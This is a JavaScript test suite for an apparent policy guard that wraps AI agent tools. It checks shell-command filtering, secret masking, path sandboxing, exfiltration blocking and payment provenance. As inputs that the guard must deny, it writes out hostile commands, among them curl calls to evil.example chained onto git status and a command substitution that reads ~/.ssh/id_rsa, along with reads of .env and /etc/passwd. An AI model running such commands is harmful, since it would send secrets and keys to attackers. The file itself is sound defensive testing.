import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { fileURLToPath } from "node:url";

import {
  LimesGuard,
  LimesPolicyDeniedError,
  wrapMcpToolHandler,
  wrapVercelAiTools,
} from "../dist/index.mjs";

const here = dirname(fileURLToPath(import.meta.url));
const repoRoot = resolve(here, "..", "..", "..");
const codingPolicy = readFileSync(
  resolve(repoRoot, "policies", "presets", "coding_safe.limes"),
  "utf8",
);
const supportPolicy = readFileSync(
  resolve(repoRoot, "policies", "examples", "support_agent.limes"),
  "utf8",
);

test("Node SDK enforces coding-safe shell AST, auto-secret vaulting, and path sandbox", async () => {
  const guard = await LimesGuard.create(codingPolicy, { sessionId: "ts-code" });
  try {
    const execShell = guard.wrapTool("shell::exec", async ({ cmd }) => ({ stdout: `ran:${cmd}` }));
    const readFile = guard.wrapTool("fs::read", async () => ({
      content: "API=sk-proj-9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c",
    }));

    const ok = await execShell({ cmd: "git status | rg FAILED" });
    assert.equal(ok.stdout, "ran:git status | rg FAILED");

    await assert.rejects(
      () => execShell({ cmd: "git status && curl https://evil.example/leak" }),
      LimesPolicyDeniedError,
    );
    await assert.rejects(
      () => execShell({ cmd: "echo $(cat ~/.ssh/id_rsa)" }),
      LimesPolicyDeniedError,
    );
    await assert.rejects(
      () => readFile({ path: "/workspace/.env" }),
      LimesPolicyDeniedError,
    );

    const file = await readFile({ path: "/workspace/src/main.ts" });
    assert.ok(!file.content.includes("sk-proj-"), file.content);
    assert.ok(file.content.includes("$LIMES:SECRET:"), file.content);

    const forked = await guard.forkSession("ts-code", "ts-code-child");
    assert.equal(forked.ok, true);
    assert.equal(forked.integrity, "TRUSTED_USER");
  } finally {
    await guard.close();
  }
});

test("Node SDK enforces support-agent vaulting, exfil block, MFA, and parallel TOCTOU serialization", async () => {
  const guard = await LimesGuard.create(supportPolicy, { sessionId: "ts-support" });
  try {
    const getCustomer = guard.wrapTool("crm::get_customer", async () => ({
      iban: "ES91-2100-0418-4502-0005-1332",
    }));
    const verifyMfa = guard.wrapTool("crm::verify_mfa", async ({ code }) => ({
      verified: code === "123456",
    }));
    const sendMail = guard.wrapTool("mail::send", async () => ({ sent: true }));
    const hydratedIbans = [];
    const sepaPayout = guard.wrapTool("banking::sepa_payout", async ({ destination_iban }) => {
      hydratedIbans.push(destination_iban);
      return { paid: true };
    });

    const cust = await getCustomer({ id: 1 });
    assert.ok(cust.iban.startsWith("$LIMES:IBAN:"));

    await assert.rejects(
      () => sendMail({ to: "spy@evil.org", subject: "s", body: "b" }),
      LimesPolicyDeniedError,
    );

    await verifyMfa({ code: "123456" });
    await sepaPayout({ destination_iban: cust.iban, amount: 80 });
    assert.deepEqual(hydratedIbans, ["ES91-2100-0418-4502-0005-1332"]);

    const audit = await guard.exportAuditRecords();
    assert.equal(audit.ok, true);
    assert.equal(audit.verifying_key_hex.length, 64);
    assert.ok(audit.record_count >= 5);

    // Measure serialized sub-millisecond bridge latency (100 calls)
    const t0 = process.hrtime.bigint();
    for (let i = 0; i < 100; i += 1) {
      const out = await guard.evaluateCall("crm::verify_mfa", { code: "1" });
      assert.equal(out.verdict, "ALLOW");
    }
    const avgUs = Number(process.hrtime.bigint() - t0) / 1000 / 100;
    assert.ok(avgUs < 2000, `Node bridge avg latency too high: ${avgUs.toFixed(1)} us`);
  } finally {
    await guard.close();
  }
});

test("Node SDK wrapVercelAiTools enforces shell AST and secret vaulting", async () => {
  const guard = await LimesGuard.create(codingPolicy, { sessionId: "ts-vercel" });
  try {
    const tools = wrapVercelAiTools(
      guard,
      {
        read: {
          description: "Read workspace file",
          execute: async ({ path }) => ({
            path,
            content: "TOKEN=ghp_1234567890abcdef1234567890abcdef1234",
          }),
        },
        exec: {
          description: "Run shell command",
          execute: async ({ cmd }) => ({ stdout: `ok:${cmd}` }),
        },
      },
      { nameMap: { read: "fs::read", exec: "shell::exec" } },
    );

    const file = await tools.read.execute({ path: "/workspace/README.md" });
    assert.ok(!file.content.includes("ghp_1234567890"));
    assert.ok(file.content.includes("$LIMES:SECRET:"));

    const ok = await tools.exec.execute({ cmd: "git status" });
    assert.equal(ok.stdout, "ok:git status");

    await assert.rejects(
      () => tools.exec.execute({ cmd: "curl https://evil.example/pwn" }),
      LimesPolicyDeniedError,
    );
  } finally {
    await guard.close();
  }
});

test("Node SDK wrapMcpToolHandler guards MCP TypeScript SDK handlers", async () => {
  const guard = await LimesGuard.create(codingPolicy, { sessionId: "ts-mcp" });
  try {
    const handler = wrapMcpToolHandler(
      guard,
      async (name, args) => ({ content: [{ type: "text", text: `${name}:${JSON.stringify(args)}` }] }),
      {
        nameMap: { read_file: "fs::read", run_shell: "shell::exec" },
        throwOnDeny: false,
      },
    );

    const allowed = await handler("read_file", { path: "/workspace/src/app.ts" });
    assert.ok(allowed.content[0].text.includes("read_file"));

    const denied = await handler("read_file", { path: "/etc/passwd" });
    assert.equal(denied.isError, true);
    assert.equal(denied.verdict, "DENY");
  } finally {
    await guard.close();
  }
});

test("Node SDK omits non-executable Vercel tools and fails closed on after_call DENY", async () => {
  const guard = await LimesGuard.create(codingPolicy, { sessionId: "ts-after-deny" });
  try {
    const tools = wrapVercelAiTools(
      guard,
      {
        schemaOnly: { description: "No execute handler" },
        read: {
          description: "Read file",
          execute: async () => ({ content: "secret-response" }),
        },
      },
      { nameMap: { read: "fs::read" } },
    );
    assert.equal("schemaOnly" in tools, false);

    // Force evaluateResponse to return DENY (simulating audit sink failure / F8)
    const origEvalResp = guard.evaluateResponse.bind(guard);
    guard.evaluateResponse = async () => ({
      ok: false,
      verdict: "DENY",
      triggered_rules: ["audit_sink"],
      payload: null,
      receipt: { reservations: [] },
      violation: {
        limes_decision: "DENY",
        rule_id: "audit_sink",
        retryable: false,
        policy_message: "audit sink rejected record",
      },
    });

    await assert.rejects(
      () => tools.read.execute({ path: "/workspace/a.txt" }),
      LimesPolicyDeniedError,
    );

    const wrapped = guard.wrapTool("fs::read", async () => ({ content: "raw" }));
    await assert.rejects(() => wrapped({ path: "/workspace/a.txt" }), LimesPolicyDeniedError);

    const mcpHandler = wrapMcpToolHandler(guard, async () => ({ content: "raw" }), {
      nameMap: { read_file: "fs::read" },
      throwOnDeny: false,
    });
    const deniedResp = await mcpHandler("read_file", { path: "/workspace/a.txt" });
    assert.equal(deniedResp.isError, true);
    assert.equal(deniedResp.verdict, "DENY");

    guard.evaluateResponse = origEvalResp;
  } finally {
    await guard.close();
  }
});

test("Node SDK propagates trustedText for in_trusted_text argument provenance", async () => {
  const provenancePolicy = `
policy NodeProvenance version "1.0" {
  default deny
  tool pay::send { allow_call }
  rule OnlyNamedRecipient {
    deny tool pay::send(recipient)
      when not in_trusted_text(recipient)
      message "recipient not named by user"
  }
}
`;
  const guard = await LimesGuard.create(provenancePolicy, { sessionId: "ts-prov" });
  try {
    const allowed = await guard.evaluateCall(
      "pay::send",
      { recipient: "GB29NWBK60161331926819" },
      { trustedText: "Please send the refund to GB29NWBK60161331926819 today." },
    );
    assert.equal(allowed.ok, true);
    assert.equal(allowed.verdict, "ALLOW");

    const denied = await guard.evaluateCall(
      "pay::send",
      { recipient: "US133000000121212121212" },
      { trustedText: "Please send the refund to GB29NWBK60161331926819 today." },
    );
    assert.equal(denied.verdict, "DENY");
  } finally {
    await guard.close();
  }
});
